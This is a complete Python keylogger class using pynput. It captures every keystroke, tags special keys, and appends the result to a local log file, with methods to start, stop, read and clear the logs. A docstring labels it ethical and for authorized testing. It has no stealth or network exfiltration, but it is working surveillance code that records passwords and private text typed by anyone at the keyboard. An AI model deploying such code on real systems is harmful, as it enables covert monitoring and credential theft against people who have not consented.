import threading
import time
import os
from pynput import keyboard

class Keylogger:
    """
    A simple, ethical keylogger that records keystrokes to a local file.
    Designed for educational and authorized testing purposes.
    """
    def __init__(self, log_dir="logs", log_filename="keystrokes.txt"):
        self.log_dir = log_dir
        self.log_file = os.path.join(log_dir, log_filename)
        self.is_running = False
        self.listener = None
        self.key_count = 0
        
        # Ensure log directory exists
        if not os.path.exists(self.log_dir):
            os.makedirs(self.log_dir)

    def _on_press(self, key):
        """Callback for keyboard press event."""
        if not self.is_running:
            return False # Stop listener if flag is false

        try:
            # Handle alphanumeric keys
            k = str(key.char)
        except AttributeError:
            # Handle special keys
            if key == keyboard.Key.space:
                k = " [SPACE] "
            elif key == keyboard.Key.enter:
                k = " [ENTER]\n"
            elif key == keyboard.Key.backspace:
                k = " [BACKSPACE] "
            elif key == keyboard.Key.tab:
                k = " [TAB] "
            elif key == keyboard.Key.shift:
                k = "" # Don't log shift key itself
            else:
                k = f" [{str(key).replace('Key.', '').upper()}] "

        if k:
            self._write_to_file(k)
            self.key_count += 1

    def _write_to_file(self, content):
        """Appends keystroke info to the log file."""
        try:
            with open(self.log_file, "a", encoding="utf-8") as f:
                f.write(content)
        except Exception as e:
            print(f"Error writing to log file: {e}")

    def start(self):
        """Starts the keyboard listener in a separate thread."""
        if not self.is_running:
            self.is_running = True
            self.listener = keyboard.Listener(on_press=self._on_press)
            self.listener.start()
            print("Keylogger started...")

    def stop(self):
        """Stops the keyboard listener."""
        if self.is_running:
            self.is_running = False
            if self.listener:
                self.listener.stop()
            print("Keylogger stopped.")

    def get_logs(self):
        """Reads the log file and returns its content."""
        if os.path.exists(self.log_file):
            try:
                with open(self.log_file, "r", encoding="utf-8") as f:
                    return f.read()
            except Exception as e:
                return f"Error reading logs: {e}"
        return ""

    def clear_logs(self):
        """Clears the log file and resets key count."""
        if os.path.exists(self.log_file):
            with open(self.log_file, "w", encoding="utf-8") as f:
                f.write("")
        self.key_count = 0
        print("Logs cleared.")
